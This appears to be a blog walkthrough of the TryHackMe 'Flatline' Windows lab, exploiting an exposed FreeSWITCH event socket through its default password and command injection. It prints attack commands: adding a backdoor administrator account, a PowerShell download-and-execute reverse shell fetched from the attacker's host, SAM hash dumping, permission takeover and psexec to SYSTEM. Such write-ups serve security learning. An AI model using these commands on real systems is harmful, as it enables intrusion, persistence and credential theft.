---
title: "TryHackMe Flatline Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-07-24 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,Flatline,Walkthrough,Windows]
image :
    path : /assets/img/flatline/banner.png
---

- Flatline is a Windows Easy level machine on TryHackMe built around a FreeSWITCH install . we abuse an unauthenticated command injection in the FreeSWITCH event socket to get code execution , drop a reverse shell , and from there we already have enough rights to grab both flags and pop a SYSTEM shell .

| Name       | Flatline  |
| ---------- | --------- |
| Level      | Easy      |
| Technology | Windows   |
| Platform   | Tryhackme |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- the box drops icmp , so nmap with `-Pn` again . only two things stood out .

```bash
nmap 10.10.109.232 --min-rate=1000 -Pn
```

```
PORT     STATE SERVICE          VERSION
3389/tcp open  ms-wbt-server    Microsoft Terminal Services
8021/tcp open  freeswitch-event FreeSWITCH mod_event_socket
```

- RDP on 3389 and , more interestingly , `FreeSWITCH mod_event_socket` on 8021 . FreeSWITCH's event socket ships with a well known default password ( `ClueCon` ) and is affected by an unauthenticated command injection ( CVE-2021-37624 style ) that lets us run system commands through its `bgapi` / `system` interface .

![](/assets/img/flatline/20241026095810.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- i first tried a couple of metasploit modules , but one failed to return a session and the other only confirmed the target was vulnerable .

![](/assets/img/flatline/20241026095827.png)

![](/assets/img/flatline/20241026100013.png)

- so i went with the manual public exploit , which connects to the event socket , authenticates with the default password and runs arbitrary commands . this time it worked .

![](/assets/img/flatline/20241026100317.png)

- with command execution confirmed , i used it to enumerate the box , check the users , and then create myself a fresh administrator account ( RDP is open , so this gives me a clean way back in ) .

```bash
python exploit.py <IP> 'net user /add viper Password123 && net localgroup "Administrators" /add viper'
```

![](/assets/img/flatline/20241026100833.png)

- i also caught a proper reverse shell back to my listener using a nishang one liner so i could work interactively .

```
powershell IEX (New-Object Net.WebClient).DownloadString('http://<my-ip>:8990/rev.exe')
```

![](/assets/img/flatline/20241026114219.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
---------
- the FreeSWITCH service was running with enough privileges that i could already dump the SAM hashes , which gave me the Administrator NTLM hash .

```
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<redacted>:::
Nekrotic:1000:aad3b435b51404eeaad3b435b51404ee:<redacted>:::
```

![](/assets/img/flatline/20241026104606.png)

- both flags live on the `Nekrotic` user's desktop . they were locked down at first , so i took ownership and granted myself full control before reading them .

```powershell
takeown /R /F *.*
icacls "root.txt" /q /c /t /grant Users:F
```

```powershell
type C:\Users\Nekrotic\Desktop\user.txt
type C:\Users\Nekrotic\Desktop\root.txt
```

![](/assets/img/flatline/20241026120257.png)

- and to fully close it out , since we control an administrator , spinning up a SYSTEM shell is just a psexec away .

```
psexec.exe -accepteula -s cmd.exe
```

- that's Flatline done . the whole box hinges on recognising the exposed FreeSWITCH event socket and its default creds , turning that into command execution , and then abusing the service's own privileges to own the host .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
